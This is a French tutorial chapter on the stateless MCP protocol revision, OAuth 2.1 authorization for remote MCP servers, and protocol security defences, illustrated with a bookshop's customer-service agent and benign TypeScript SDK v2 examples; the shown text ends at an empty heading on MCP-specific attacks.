---
title: "MCP sans état, autorisation et sécurité"
order: 10.5
niveau: avancé
publishedAt: "2026-12-11"
updatedAt: "2026-12-11"
---

# MCP sans état, autorisation et sécurité

**Question du chapitre : comment un serveur MCP distant tient-il la charge, authentifie-t-il ses clients et résiste-t-il aux serveurs malveillants, maintenant que le protocole ne garde plus d'état entre deux requêtes ?**

Comptoir, la boutique en ligne d'une librairie indépendante, veut brancher l'agent de son service client sur ses commandes et ses retours. Un serveur stdio lancé sur le poste d'un développeur ne suffit plus : le serveur doit tourner à distance, sur plusieurs instances, derrière un répartiteur de charge, et n'accepter que des clients autorisés. L'hôte, le client, le serveur et les trois primitives sont posés dans le [chapitre sur MCP](/agentic-coding/09-mcp/). Restent trois problèmes de production : tenir la charge avec la révision `2026-07-28`, qui rend le protocole sans état, authentifier les clients avec OAuth 2.1, et résister aux serveurs malveillants. Les faits datés décrivent la spécification et les SDK en décembre 2026.

## Du protocole à session au protocole sans état

Jusqu'à la révision `2025-11-25`, une connexion MCP commençait par une poignée de main. Le client envoyait `initialize` avec sa version de protocole et ses capacités, le serveur répondait avec les siennes, puis le client confirmait par la notification `notifications/initialized`. Sur Streamable HTTP, le serveur pouvait aussi attribuer un identifiant de session dans l'en-tête `Mcp-Session-Id`, que le client renvoyait à chaque requête et fermait par un `DELETE`. Le serveur gardait donc en mémoire, pour chaque session, la version négociée, les capacités du client et parfois des flux ouverts.

La révision `2026-07-28` supprime la poignée de main et la session ([changelog de la révision](https://modelcontextprotocol.io/specification/2026-07-28/changelog), propositions SEP-2575 et SEP-2567). Chaque requête porte elle-même sa version et les capacités du client dans le champ `_meta`, sous des clés préfixées par `io.modelcontextprotocol/`. Le serveur accepte ou refuse chaque requête indépendamment, sans se souvenir de la précédente.

```json
{
  "jsonrpc": "2.0",
  "id": 1,
  "method": "tools/call",
  "params": {
    "name": "get_order",
    "arguments": { "orderId": "CMD-1042" },
    "_meta": {
      "io.modelcontextprotocol/protocolVersion": "2026-07-28",
      "io.modelcontextprotocol/clientInfo": { "name": "agent-sav", "version": "1.0.0" },
      "io.modelcontextprotocol/clientCapabilities": {}
    }
  }
}
```

Le serveur s'identifie de la même façon dans le `_meta` de chaque résultat, avec la clé `io.modelcontextprotocol/serverInfo`. Pour que le client puisse connaître les versions et capacités d'un serveur sans tâtonner, la révision ajoute la méthode `server/discover`, que tout serveur doit implémenter. Sa réponse liste `supportedVersions`, `capabilities`, d'éventuelles `instructions` pour le modèle, et deux champs de cache, `ttlMs` et `cacheScope`. Si un client demande une version que le serveur ne parle pas, celui-ci répond par l'erreur `UnsupportedProtocolVersionError` (code `-32022`), qui contient la liste des versions acceptées. Le client choisit alors une version commune et renvoie sa requête.

La révision retire aussi les mécanismes qui supposaient une connexion durable. `ping` et `logging/setLevel` disparaissent. Le flux `GET` permanent et `resources/subscribe` cèdent la place à une requête `subscriptions/listen`, dont la réponse reste ouverte pour les seules notifications choisies par le client. Un flux SSE coupé n'est plus reprenable avec `Last-Event-ID` : le client renvoie la requête avec un nouvel identifiant.

Le tableau résume ce qui change entre les deux révisions.

| Aspect | `2025-11-25` | `2026-07-28` |
| --- | --- | --- |
| Ouverture | Poignée de main `initialize` puis `notifications/initialized` | Aucune, `server/discover` facultatif côté client |
| Version et capacités du client | Négociées une fois, gardées par le serveur | Répétées dans `_meta` à chaque requête |
| Session HTTP | En-tête `Mcp-Session-Id` attribué par le serveur | Supprimée, état métier passé en argument d'outil |
| Requêtes du serveur vers le client | Envoyées sur un flux SSE | Renvoyées dans le résultat, puis requête rejouée |
| Notifications de changement | Flux `GET` et `resources/subscribe` | Requête `subscriptions/listen` |
| Reprise d'un flux coupé | `Last-Event-ID` | Aucune, la requête est renvoyée |

## Un serveur Streamable HTTP derrière un répartiteur de charge

Le serveur MCP de Comptoir tourne sur trois instances derrière un répartiteur de charge, pour absorber les pics de décembre. Avec la révision `2025-11-25`, une session ouverte sur l'instance A n'existe que dans la mémoire de A. Le répartiteur devait donc renvoyer toute la session vers A (*sticky sessions*, par hachage de `Mcp-Session-Id`) ou partager l'état dans un magasin commun comme Redis. Quand un outil demandait une confirmation à l'utilisateur, la réponse du client devait même revenir à l'instance précise qui attendait au milieu de l'appel.

Avec la révision `2026-07-28`, n'importe quelle instance peut traiter n'importe quelle requête, puisque chaque requête contient tout ce qu'il faut pour la servir. Le répartiteur redevient un répartiteur HTTP ordinaire. La spécification aide aussi les intermédiaires : chaque `POST` porte les en-têtes `MCP-Protocol-Version`, `Mcp-Method` (la méthode JSON-RPC) et, pour `tools/call`, `resources/read` et `prompts/get`, `Mcp-Name` (le nom de l'outil ou l'URI de la ressource). Une passerelle peut donc router `tools/call` vers un groupe d'instances et limiter le débit d'un outil précis sans lire le corps JSON. Le serveur doit vérifier que ces en-têtes correspondent au corps et répondre sinon `400` avec l'erreur `HeaderMismatch` (code `-32020`), pour qu'une passerelle et le serveur ne lisent jamais deux requêtes différentes.

```mermaid
flowchart LR
    accTitle: Répartition de charge avant et après la révision sans état
    accDescr: Avec la révision 2025-11-25, le répartiteur doit renvoyer chaque session vers l'instance qui la détient ou partager l'état dans un magasin commun. Avec la révision 2026-07-28, chaque requête porte sa version et ses capacités, et n'importe quelle instance peut la servir.
    subgraph Avant["Révision 2025-11-25"]
        C1["Client"] -->|"Mcp-Session-Id : s-81"| R1["Répartiteur collant"]
        R1 --> A1["Instance A : détient s-81"]
        R1 -.->|"interdit pour s-81"| B1["Instance B"]
        A1 <--> S1[("Magasin de sessions partagé")]
        B1 <--> S1
    end
    subgraph Apres["Révision 2026-07-28"]
        C2["Client"] -->|"_meta + Mcp-Method"| R2["Répartiteur ordinaire"]
        R2 --> A2["Instance A"]
        R2 --> B2["Instance B"]
        R2 --> D2["Instance C"]
    end
```

L'état métier ne disparaît pas pour autant. Un retour de commande s'étale sur plusieurs appels d'outil : ouvrir le retour, ajouter les articles, choisir le mode de remboursement. La spécification recommande de le porter explicitement : un outil de création renvoie un identifiant opaque (par exemple `ret_7f3c9a`), que le modèle repasse en argument aux appels suivants, et le serveur stocke le retour sous cette clé dans sa base. La page [Security Best Practices](https://modelcontextprotocol.io/docs/2026-07-28/tutorials/security/security_best_practices) nomme le risque associé, le détournement d'identifiant d'état (*state handle hijacking*) : posséder `ret_7f3c9a` ne prouve rien. Le serveur doit générer ces identifiants avec un aléa cryptographique, leur donner une durée de vie et les lier à l'utilisateur authentifié, par exemple en stockant l'état sous la clé `<sub du jeton>:<identifiant>`.

Le sans-état a aussi un coût. Les métadonnées répétées pèsent un peu moins de 200 octets par requête pour un client sans capacité déclarée, ce qui reste négligeable. La perte de la reprise de flux pèse davantage : si la connexion casse pendant un `tools/call` qui crée un remboursement, le client renvoie la requête sans savoir si la première a abouti. Un outil qui écrit doit donc accepter une clé d'idempotence ou vérifier l'existence de l'opération avant de la refaire. Enfin, `subscriptions/listen` reste un flux long : sur plusieurs instances, une notification `notifications/tools/list_changed` émise par l'instance A doit atteindre un client abonné sur l'instance C, ce qui demande un bus de messages partagé (le SDK TypeScript v2 prévoit pour cela une option `bus`).

## Ce que la révision change pour un client

Côté client, la connexion n'a plus d'étape d'ouverture obligatoire. Le client peut appeler `tools/list` directement avec son `_meta` et traiter `UnsupportedProtocolVersionError` s'il s'est trompé de version, ou appeler `server/discover` d'abord et garder la réponse en cache pendant `ttlMs` millisecondes.

Pendant la transition, un client doit parler aux deux générations de serveurs. La [page de versionnement](https://modelcontextprotocol.io/specification/2026-07-28/basic/versioning) appelle *legacy* les révisions à poignée de main (`2025-11-25` et avant) et *modern* les révisions à métadonnées par requête. Sur stdio, le client envoie `server/discover` en sonde et revient à `initialize` si la réponse n'est pas une erreur moderne reconnue. Sur HTTP, il tente une requête moderne et inspecte le corps d'une éventuelle réponse `400` : une erreur JSON-RPC moderne signale un serveur récent qui refuse seulement la version, un corps vide ou inconnu signale un ancien serveur. Le client garde ce verdict pour la durée de vie du processus stdio ou de l'origine HTTP.

Le client hérite enfin de ce que la session masquait : renvoyer toute requête dont le flux a cassé et conserver les identifiants d'état confiés par le serveur. Ni lui ni le serveur ne doivent fonder une décision de sécurité sur `serverInfo` ou `clientInfo`, des déclarations que personne ne vérifie.

## Les requêtes en plusieurs allers-retours

Un outil a parfois besoin d'une information en cours d'exécution. Chez Comptoir, l'outil `create_refund` doit faire confirmer le montant par l'employé du service client avant de déclencher un remboursement de 34,50 €. Avec la révision `2025-11-25`, le serveur envoyait une requête `elicitation/create` au client sur le flux SSE ouvert, et l'appel restait suspendu sur une instance précise en attendant la réponse.

La révision `2026-07-28` remplace ce mécanisme par les **requêtes en plusieurs allers-retours** (*Multi Round-Trip Requests*, MRTR, [SEP-2322](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr)). Au lieu de suspendre l'appel, le serveur termine la requête avec un résultat intermédiaire de type `InputRequiredResult` (`resultType: "input_required"`). Ce résultat contient un dictionnaire `inputRequests` (les questions, chacune sous une clé choisie par le serveur) et un champ `requestState`, une chaîne opaque où le serveur encode ce dont il aura besoin pour reprendre. Le client collecte les réponses, puis renvoie la requête d'origine avec un nouvel identifiant JSON-RPC, les réponses dans `inputResponses` et le `requestState` recopié octet pour octet. L'instance qui reçoit cette seconde requête n'a besoin de rien d'autre pour terminer.

```mermaid
sequenceDiagram
    accTitle: Confirmation d'un remboursement par requêtes en plusieurs allers-retours
    accDescr: L'agent du service client appelle create_refund. Une première instance du serveur Comptoir répond par un résultat input_required contenant une demande de confirmation et un état chiffré. Le client demande la confirmation à l'employé puis rejoue l'appel, qu'une autre instance termine sans état partagé.
    participant E as Employé SAV
    participant C as Client MCP
    participant A as Instance A
    participant B as Instance B
    C->>A: tools/call create_refund (id 1)
    A-->>C: input_required : confirmer 34,50 € + requestState chiffré
    Note over A: L'instance A ne garde rien en mémoire
    C->>E: Formulaire : confirmer le remboursement ?
    E-->>C: accept, confirmé
    C->>B: tools/call create_refund (id 2) + inputResponses + requestState
    B->>B: Vérifier l'intégrité, l'utilisateur et l'expiration de requestState
    B-->>C: Résultat complete : remboursement R-5521 créé
```

Le `requestState` traverse le client, donc la spécification le traite comme une entrée contrôlée par un attaquant. Dès qu'il influence une autorisation ou une décision métier, le serveur doit le protéger en intégrité (HMAC ou chiffrement authentifié AEAD) et rejeter tout état qui ne se vérifie pas. Elle recommande d'y inclure l'utilisateur authentifié, une expiration courte et une empreinte de la requête d'origine, pour qu'un état volé ne serve ni à un autre utilisateur ni sur un autre appel. Ces trois protections bornent le rejeu sans garantir un usage unique : pour un remboursement, l'unicité doit être vérifiée côté serveur, par exemple avec une contrainte d'unicité sur un identifiant d'opération en base. Toutes les instances doivent aussi partager la clé de chiffrement, qui devient un secret de déploiement à faire tourner comme les autres.

## Le SDK TypeScript v2

Le SDK TypeScript v1 tenait dans un seul paquet, `@modelcontextprotocol/sdk`. La version 2, publiée le 27 juillet 2026 la veille de la révision `2026-07-28`, le découpe en `@modelcontextprotocol/server`, `@modelcontextprotocol/client` et `@modelcontextprotocol/core` (version 2.5.0 en décembre 2026). Les adaptateurs HTTP pour Node, Express, Hono et Fastify vivent dans des paquets séparés, et le SDK demande Node.js 20 ou plus. Le [guide de migration](https://ts.sdk.modelcontextprotocol.io/v2/migration/upgrade-to-v2) propose un codemod, `npx @modelcontextprotocol/codemod@latest v1-to-v2 .`, pour réécrire les imports.

Le changement le plus visible porte sur les schémas. En v1, `registerTool` recevait une forme Zod brute (`{ text: z.string() }`) et le SDK imposait Zod v3. En v2, `inputSchema` et `outputSchema` acceptent tout objet conforme à [Standard Schema](https://standardschema.dev/), une interface commune aux bibliothèques de validation, à condition qu'il sache aussi produire un JSON Schema (l'interface `StandardJSONSchemaV1`). Zod v4 (4.2 ou plus) et ArkType la remplissent directement. Valibot la remplit à travers `toStandardJsonSchema` du paquet `@valibot/to-json-schema`, et un schéma Valibot passé tel quel échoue à l'appel de `tools/list` avec un message explicite. Un JSON Schema écrit à la main passe par `fromJsonSchema()`. Zod v3 n'est plus accepté, et le paquet serveur garde Zod v4 comme dépendance interne même si tes outils utilisent une autre bibliothèque.

Le second changement porte sur le service. Un serveur v2 se construit par une fabrique, une fonction qui renvoie un `McpServer` neuf : `serveStdio(fabrique)` pour stdio, `createMcpHandler(fabrique)` pour HTTP, qui appelle la fabrique à chaque requête. La même fabrique sert les clients des deux générations. Mettre à jour le paquet ne suffit pas à parler la nouvelle révision : un serveur qui garde `server.connect(new StdioServerTransport())` ne sert que les clients `2025`. Côté client, la négociation est par défaut en mode `legacy` : il faut passer `versionNegotiation: { mode: "auto" }` pour sonder le serveur, ou `{ mode: { pin: "2026-07-28" } }` pour exiger la nouvelle révision. Dans une installation mixte, les deux côtés retombent sur la révision commune la plus récente, `2025-11-25`.

<details class="course-details">
<summary>Aller plus loin : le serveur count_characters réécrit avec le SDK v2</summary>

Cet exemple reprend l'outil `count_characters` du [chapitre sur MCP](/agentic-coding/09-mcp/#json-rpc-versions-et-transports) et l'adapte au SDK v2. Il a été exécuté en décembre 2026 avec Bun 1.3.11, `@modelcontextprotocol/server` et `@modelcontextprotocol/client` 2.5.0 et Zod 4.6.

```bash
mkdir mcp-v2 && cd mcp-v2
bun init -y
bun add @modelcontextprotocol/server@2 @modelcontextprotocol/client@2 zod@4
```

`server.ts` :

```typescript
import { McpServer } from "@modelcontextprotocol/server";
import { serveStdio } from "@modelcontextprotocol/server/stdio";
import { z } from "zod";

function createServer() {
  const server = new McpServer({ name: "workshop-tools", version: "2.0.0" });

  server.registerTool(
    "count_characters",
    {
      description: "Compte les points de code Unicode d'un texte.",
      inputSchema: z.object({ text: z.string().max(10_000) }),
      outputSchema: z.object({ count: z.number().int().nonnegative() }),
      annotations: { readOnlyHint: true, idempotentHint: true, openWorldHint: false },
    },
    async ({ text }) => {
      const output = { count: Array.from(text).length };
      return {
        content: [{ type: "text", text: JSON.stringify(output) }],
        structuredContent: output,
      };
    },
  );

  return server;
}

serveStdio(createServer);
```

`client.ts` :

```typescript
import assert from "node:assert/strict";
import { fileURLToPath } from "node:url";
import { Client } from "@modelcontextprotocol/client";
import { StdioClientTransport } from "@modelcontextprotocol/client/stdio";

const client = new Client(
  { name: "workshop-harness", version: "2.0.0" },
  { versionNegotiation: { mode: { pin: "2026-07-28" } } },
);
const transport = new StdioClientTransport({
  command: process.execPath,
  args: ["run", fileURLToPath(new URL("./server.ts", import.meta.url))],
});

try {
  await client.connect(transport);
  assert.equal(client.getProtocolEra(), "modern");
  console.log(client.getDiscoverResult()?.supportedVersions); // [ "2026-07-28" ]

  const { tools } = await client.listTools();
  assert(tools.some((tool) => tool.name === "count_characters"));

  const result = await client.callTool({ name: "count_characters", arguments: { text: "Salut 🤖" } });
  assert(!result.isError);
  assert.deepEqual(result.structuredContent, { count: 7 });

  const invalid = await client.callTool({ name: "count_characters", arguments: { text: 42 } });
  assert.equal(invalid.isError, true);
} finally {
  await client.close();
}
```

Trois différences avec la version v1. Les imports viennent de deux paquets distincts avec des sous-chemins `/stdio`. Les schémas sont des objets `z.object(...)` complets et non des formes brutes. Le serveur passe par une fabrique servie par `serveStdio`, ce qui lui permet de répondre à `server/discover`. Sans l'option `versionNegotiation`, le même client se connecte en mode `legacy` et négocie `2025-11-25` par la poignée de main `initialize`, ce qui fonctionne aussi puisque `serveStdio` sert les deux générations.

Pour utiliser Valibot à la place de Zod, ajoute `valibot` et `@valibot/to-json-schema`, puis enveloppe chaque schéma :

```typescript
import { toStandardJsonSchema } from "@valibot/to-json-schema";
import * as v from "valibot";

const inputSchema = toStandardJsonSchema(v.object({ text: v.pipe(v.string(), v.maxLength(10_000)) }));
```

</details>

## Le serveur MCP comme ressource protégée OAuth

Un serveur stdio récupère ses secrets dans son environnement. Un serveur distant comme celui de Comptoir doit savoir qui l'appelle. La [spécification d'autorisation](https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization) s'appuie sur OAuth 2.1 et répartit trois rôles. Le serveur MCP est un **serveur de ressources** : il accepte des jetons d'accès et ne les émet pas. Le **serveur d'autorisation** authentifie l'utilisateur et émet les jetons, et il peut être le fournisseur d'identité existant de l'entreprise. Le client MCP, dans l'hôte, est un **client OAuth** qui agit pour le compte de l'utilisateur.

Le client ne connaît d'abord que l'URL du serveur MCP, par exemple `https://mcp.comptoir.example/mcp`. La découverte part de là. Sa première requête sans jeton reçoit une réponse `401` avec un en-tête `WWW-Authenticate` qui pointe vers le document de **métadonnées de ressource protégée** (*Protected Resource Metadata*, [RFC 9728](https://datatracker.ietf.org/doc/html/rfc9728)). Si l'en-tête manque, le client essaie l'URI bien connue construite sur le chemin du serveur, `/.well-known/oauth-protected-resource/mcp`, puis celle de la racine. Ce document nomme la ressource, ses serveurs d'autorisation (champ `authorization_servers`, au moins un) et les portées disponibles. Le client récupère ensuite les métadonnées du serveur d'autorisation, en essayant dans l'ordre l'URI OAuth 2.0 de la [RFC 8414](https://datatracker.ietf.org/doc/html/rfc8414) puis celle d'OpenID Connect Discovery, et rejette tout document dont le champ `issuer` ne correspond pas exactement à l'URL interrogée.

Le parcours d'autorisation proprement dit est un flux à code d'autorisation avec PKCE (méthode `S256`), une extension d'OAuth où le client prouve, au moment d'échanger le code contre un jeton, qu'il est bien celui qui a lancé la demande. Le client ajoute à la demande d'autorisation et à la demande de jeton un paramètre `resource` qui nomme le serveur MCP visé, puis vérifie au retour que le paramètre `iss` de la réponse correspond au serveur d'autorisation qu'il avait noté ([RFC 9207](https://datatracker.ietf.org/doc/html/rfc9207)). Depuis la révision `2026-07-28`, le client doit faire cette vérification dès que `iss` est présent. Cette dernière vérification bloque l'attaque par confusion (*mix-up*), où un serveur d'autorisation malveillant récupère un code émis par un serveur honnête. PKCE seul ne la bloque pas, puisque le client enverrait son vérificateur au mauvais serveur.

```mermaid
sequenceDiagram
    accTitle: Parcours d'autorisation OAuth 2.1 d'un serveur MCP distant
    accDescr: Le client reçoit un 401 du serveur MCP de Comptoir, lit ses métadonnées de ressource protégée, découvre le serveur d'autorisation, obtient un code par le navigateur avec PKCE et le paramètre resource, vérifie l'émetteur, échange le code contre un jeton lié au serveur MCP, puis rejoue sa requête avec ce jeton.
    participant N as Navigateur
    participant C as Client MCP
    participant M as Serveur MCP Comptoir
    participant A as Serveur d'autorisation
    C->>M: POST /mcp sans jeton
    M-->>C: 401 + WWW-Authenticate resource_metadata, scope orders:read
    C->>M: GET /.well-known/oauth-protected-resource/mcp
    M-->>C: resource, authorization_servers, scopes_supported
    C->>A: GET /.well-known/oauth-authorization-server
    A-->>C: Métadonnées et issuer
    Note over C: Identifiant client, PKCE, resource, issuer noté
    C->>N: Ouvrir l'URL d'autorisation + code_challenge + resource
    N->>A: Connexion et consentement de l'employé
    A-->>N: Redirection avec code + iss
    N-->>C: Code d'autorisation
    C->>C: Vérifier iss
    C->>A: Échange du code + code_verifier + resource
    A-->>C: Jeton d'accès avec audience mcp.comptoir.example
    C->>M: POST /mcp + Authorization Bearer
    M->>M: Vérifier signature, expiration, audience et portées
    M-->>C: Réponse MCP
```

Les portées suivent le principe du moindre privilège. Le serveur indique dans l'en-tête `WWW-Authenticate` la portée nécessaire à la requête (`orders:read` pour consulter une commande). Quand l'agent tente ensuite un remboursement, le serveur répond `403` avec `error="insufficient_scope"` et `scope="refunds:write"`. Le client relance alors une autorisation avec l'union des portées déjà obtenues et de la nouvelle (*step-up*), ce qui fait apparaître un consentement explicite au moment où l'agent veut écrire. La contrepartie est une interruption de plus pour l'employé, que la spécification limite en demandant au serveur de réclamer en une fois toutes les portées d'une opération.

<details class="course-details">
<summary>Aller plus loin : le serveur Comptoir en Streamable HTTP avec vérification de jeton</summary>

Cette esquisse sert un outil `get_order` en HTTP avec le SDK v2 et Bun. Elle publie le document de métadonnées de ressource protégée, renvoie un `401` sans jeton valide et transmet le jeton vérifié au gestionnaire MCP. Le dictionnaire `TOKENS` remplace le serveur d'autorisation : en production, la vérification contrôle la signature d'un JWT ou appelle l'introspection du serveur d'autorisation. Le scénario a été exécuté avec un client SDK v2 épinglé sur `2026-07-28`, qui a obtenu `401` sans jeton, un refus avec un jeton émis pour une autre API, puis la commande `CMD-1042`.

```typescript
import { createMcpHandler, McpServer, type AuthInfo } from "@modelcontextprotocol/server";
import { z } from "zod";

const RESOURCE = "https://mcp.comptoir.example/mcp";
const PRM_URL = "https://mcp.comptoir.example/.well-known/oauth-protected-resource/mcp";

// Remplace le serveur d'autorisation le temps de l'exemple.
const TOKENS: Record<string, { sub: string; aud: string; scopes: string[] }> = {
  "jeton-agent": { sub: "agent-sav", aud: RESOURCE, scopes: ["orders:read"] },
};

function verifyToken(header: string | null): AuthInfo | undefined {
  const token = header?.match(/^Bearer (.+)$/)?.[1];
  const claims = token ? TOKENS[token] : undefined;
  if (!claims || claims.aud !== RESOURCE) return undefined; // jeton émis pour ce serveur seulement
  return { token: token!, clientId: claims.sub, scopes: claims.scopes, resource: new URL(RESOURCE) };
}

const ORDERS = new Map([["CMD-1042", { status: "expédiée", total: 3450 }]]);

function createServer() {
  const server = new McpServer({ name: "comptoir-sav", version: "1.0.0" });
  server.registerTool(
    "get_order",
    {
      description: "Renvoie le statut et le total (en centimes) d'une commande Comptoir.",
      inputSchema: z.object({ orderId: z.string().regex(/^CMD-\d+$/) }),
      outputSchema: z.object({ orderId: z.string(), status: z.string(), total: z.number().int() }),
      annotations: { readOnlyHint: true, openWorldHint: false },
    },
    async ({ orderId }, ctx) => {
      if (!ctx.http?.authInfo?.scopes.includes("orders:read")) {
        return { isError: true, content: [{ type: "text", text: "Portée orders:read manquante." }] };
      }
      const order = ORDERS.get(orderId);
      if (!order) return { isError: true, content: [{ type: "text", text: `Commande ${orderId} introuvable.` }] };
      const output = { orderId, ...order };
      return { content: [{ type: "text", text: JSON.stringify(output) }], structuredContent: output };
    },
  );
  return server;
}

const mcp = createMcpHandler(createServer, { legacy: "reject" });

Bun.serve({
  port: 3333,
  async fetch(request) {
    const { pathname } = new URL(request.url);
    if (pathname === "/.well-known/oauth-protected-resource/mcp") {
      return Response.json({
        resource: RESOURCE,
        authorization_servers: ["https://auth.comptoir.example"],
        scopes_supported: ["orders:read"],
      });
    }
    if (pathname !== "/mcp") return new Response("Not found", { status: 404 });
    const authInfo = verifyToken(request.headers.get("authorization"));
    if (!authInfo) {
      return new Response(null, {
        status: 401,
        headers: { "WWW-Authenticate": `Bearer resource_metadata="${PRM_URL}", scope="orders:read"` },
      });
    }
    return mcp.fetch(request, { authInfo });
  },
});
```

L'option `legacy: "reject"` refuse les clients `2025` avec l'erreur de version, ce qui convient à un serveur interne dont l'équipe contrôle les hôtes. Un serveur public garde la valeur par défaut, `"stateless"`, qui sert les anciens clients requête par requête. Le SDK fournit aussi des aides pour l'authentification Bearer et les métadonnées, que l'esquisse écrit à la main pour montrer chaque étape.

</details>

## Enregistrer le client sans relation préalable

Avant de demander un code, le client a besoin d'un identifiant client (`client_id`) auprès du serveur d'autorisation. OAuth suppose classiquement qu'un développeur enregistre son application à la main. MCP casse cette hypothèse : un hôte comme un éditeur de code peut se connecter à des centaines de serveurs qu'il n'a jamais vus. La spécification a changé trois fois de réponse.

La révision `2025-06-18` recommandait l'**enregistrement dynamique** ([RFC 7591](https://datatracker.ietf.org/doc/html/rfc7591)) : le client envoie ses métadonnées à `POST /register` et reçoit un identifiant. Le serveur d'autorisation accumule alors un client par installation sans savoir qui se cache derrière, et ce mécanisme alimente l'attaque du député confus sur les serveurs mandataires.

La révision `2025-11-25` a introduit les **documents de métadonnées d'identifiant client** (*Client ID Metadata Documents*, CIMD) comme mécanisme recommandé. L'identifiant client devient une URL HTTPS, par exemple `https://agent.comptoir.example/oauth/client.json`, qui sert un document JSON avec au moins `client_id`, `client_name` et `redirect_uris`. Le serveur d'autorisation télécharge ce document, vérifie que `client_id` correspond exactement à l'URL, puis n'accepte que les URI de redirection listées. Le contrôle d'un domaine remplace l'enregistrement, et le même identifiant reste valable sur tous les serveurs d'autorisation. La révision `2026-07-28` a ensuite déprécié l'enregistrement dynamique, conservé au moins douze mois pour les serveurs d'autorisation qui ne connaissent pas encore CIMD.

L'ordre de préférence côté client est donc : un identifiant préenregistré s'il en a un, sinon CIMD si le serveur d'autorisation annonce `client_id_metadata_document_supported`, sinon l'enregistrement dynamique, et en dernier recours une saisie manuelle. CIMD a ses propres limites. Le serveur d'autorisation télécharge une URL fournie par un inconnu, ce qui ouvre une falsification de requête côté serveur (SSRF) s'il ne bloque pas les adresses internes. Et le document prouve le contrôle d'un domaine, pas l'identité du processus qui écoute sur une redirection `http://127.0.0.1:3000/callback` : un programme local peut se faire passer pour un client légitime en réutilisant son URL. La spécification demande au serveur d'autorisation d'afficher clairement l'hôte de redirection pendant le consentement.

## Un jeton par audience et pas de passage de jeton

Un jeton d'accès est un jeton porteur : quiconque le détient peut l'utiliser. Si le serveur d'autorisation de Comptoir émettait des jetons valables à la fois pour le serveur MCP, l'API de paiement et l'outil de facturation, un serveur MCP compromis ou malveillant pourrait rejouer le jeton reçu contre les deux autres. Les **indicateurs de ressource** ([RFC 8707](https://www.rfc-editor.org/rfc/rfc8707.html)) ferment cette porte. Le client nomme la ressource visée par le paramètre `resource` dans la demande d'autorisation et dans la demande de jeton, avec l'URI canonique du serveur (`https://mcp.comptoir.example/mcp`, sans fragment ni barre finale). Le serveur d'autorisation inscrit cette audience dans le jeton, et chaque serveur MCP doit vérifier qu'il en est bien le destinataire. La spécification oblige le client à envoyer `resource` même si le serveur d'autorisation l'ignore, pour que la protection s'active dès que celui-ci la prend en charge.

La règle symétrique s'appelle l'interdiction du **passage de jeton** (*token passthrough*). Le serveur MCP de Comptoir appelle lui-même l'API du prestataire de paiement pour rembourser. Il pourrait être tenté de transmettre tel quel le jeton reçu de l'agent. La spécification l'interdit : un serveur MCP ne doit accepter que des jetons émis pour lui, et ne doit jamais en faire transiter d'autres. Pour appeler l'API de paiement, il devient lui-même client OAuth de cette API et utilise un jeton distinct, émis pour elle. La page Security Best Practices détaille ce que coûte le raccourci : les limites de débit et les contrôles de l'API en aval reposent sur l'audience et sont contournés, les journaux attribuent la requête à la mauvaise identité, et un jeton volé sur un service ouvre tous les autres.

Quand le serveur a besoin d'un accès tiers au nom de l'utilisateur, le mode URL de l'elicitation envoie l'employé vers une page du serveur MCP qui mène le parcours OAuth avec le tiers. Le jeton tiers reste stocké côté serveur, lié à l'utilisateur, hors de portée du client et du modèle.

## Sampling, elicitation et roots

Trois primitives vont dans l'autre sens que les outils : c'est le serveur qui demande quelque chose au client. Le **sampling** permet au serveur de demander une génération au modèle de l'hôte, sans posséder sa propre clé d'API. L'**elicitation** lui permet de poser une question à l'utilisateur. Les **roots** lui indiquent les répertoires ou URI auxquels l'hôte lui donne accès. Depuis la révision `2026-07-28`, les trois passent par les requêtes en plusieurs allers-retours : elles arrivent dans `inputRequests` et leurs réponses reviennent dans `inputResponses`.

La même révision a déprécié le sampling, les roots et la journalisation (SEP-2577). Ces fonctions marchent toujours pendant au moins douze mois, mais les nouvelles implémentations ne doivent plus les adopter. Les migrations proposées sont directes : passer les répertoires en paramètre d'outil ou en configuration au lieu des roots, appeler directement l'API d'un fournisseur de modèle au lieu du sampling, écrire sur `stderr` ou utiliser OpenTelemetry au lieu de la journalisation MCP. Le sampling posait un problème de confiance difficile à résoudre : un serveur tiers rédigeait des prompts qui s'exécutaient avec le modèle, le budget et parfois le contexte de l'utilisateur.

L'elicitation reste active, avec [deux modes](https://modelcontextprotocol.io/specification/2026-07-28/client/elicitation). Le mode formulaire collecte des données structurées selon un schéma volontairement limité (objet plat de chaînes, nombres, booléens et listes de choix), et l'hôte doit afficher quel serveur demande, permettre de relire, refuser ou annuler. Un serveur ne doit pas demander de mot de passe, de clé d'API, de jeton ou de moyen de paiement dans un formulaire, car ces valeurs passeraient par le client et parfois par le contexte du modèle. Pour ces données, il utilise le mode URL : l'hôte affiche l'URL complète, met en évidence le domaine, demande le consentement, puis l'ouvre dans un navigateur que ni le client ni le modèle ne peuvent lire. Chez Comptoir, la confirmation du montant d'un remboursement passe par un formulaire, alors que le rattachement du compte du prestataire de paiement passe par une URL.

## MCP Apps et le registre officiel

**MCP Apps** permet à un serveur de renvoyer une interface et pas seulement du texte. Annoncée le 26 janvier 2026 comme la première extension officielle du protocole, prête pour la production, elle s'identifie par `io.modelcontextprotocol/ui` dans les capacités. Un outil déclare dans son `_meta` un champ `ui.resourceUri` qui pointe vers une ressource `ui://`, une page HTML que l'hôte charge et affiche dans une iframe isolée (*sandbox*). La page dialogue avec l'hôte par `postMessage` en JSON-RPC : elle peut demander des appels d'outils, que l'hôte transmet au serveur et peut soumettre à l'approbation de l'utilisateur. Pour l'agent du service client de Comptoir, un outil `show_return` pourrait afficher le bon de retour avec les articles cochés et un bouton de validation, au lieu d'une liste en texte. En décembre 2026, la documentation cite parmi les hôtes compatibles Claude, VS Code avec GitHub Copilot, Microsoft 365 Copilot, goose et Postman. Le code de la page reste celui d'un tiers : l'isolation de l'iframe protège l'hôte, pas la véracité de ce qu'elle affiche.

Le **registre MCP** officiel (`registry.modelcontextprotocol.io`) a ouvert en préversion le 8 septembre 2025, et sa [documentation](https://modelcontextprotocol.io/registry/about) le présente toujours comme une préversion en décembre 2026. Il stocke des métadonnées au format `server.json` (paquet npm, PyPI ou image de conteneur, ou URL d'un serveur distant) et pas le code. Les noms suivent un format DNS inversé (`io.github.utilisateur/serveur`) dont le registre vérifie la propriété par GitHub, DNS ou HTTP. Il ne scanne pas la sécurité des serveurs et vise les places de marché qui ajoutent leur curation, pas les hôtes directement. Un nom vérifié prouve qui a publié un serveur, pas que ce serveur est sûr.

## Les attaques propres à MCP

